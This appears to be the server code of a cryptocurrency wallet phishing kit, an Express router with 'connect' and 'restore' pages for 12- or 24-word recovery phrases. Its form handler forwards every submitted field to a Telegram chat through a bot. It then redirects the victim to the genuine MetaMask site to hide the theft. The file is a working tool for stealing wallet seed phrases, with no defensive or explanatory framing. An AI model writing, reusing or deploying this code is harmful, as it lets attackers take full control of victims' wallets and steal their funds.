import express from "express";
import { Telegraf } from "telegraf";
const router = express.Router();

const bot = new Telegraf(process.env.BOT_TOKEN);

/* GET home page */
router.get("/", (req, res) => {
  res.render("index", { title: "Home" });
});

/* Connect page */
router.get("/connect", (req, res) => {
  res.render("connect", { title: "Connect" });
});

/* Restore page */
router.get("/restore", (req, res) => {
  if (!req.query.phrases) return res.redirect("/");
  if (req.query.phrases === "12") return res.render("restore-12");
  if (req.query.phrases === "24") return res.render("restore-24");
});

/* Handle restore form */
router.post("/form-destination", async (req, res) => {
  const fields = Object.keys(req.body)
    .map((key) => `${key}: ${req.body[key]}`)
    .join("\n");

  try {
    await bot.telegram.sendMessage(process.env.CHAT_ID, `Phrases submitted:\n\n${fields}`, {
      parse_mode: "HTML",
    });
  } catch (err) {
    console.error("Telegram send error:", err);
  }

  res.redirect("https://metamask.io");
});

export default router;
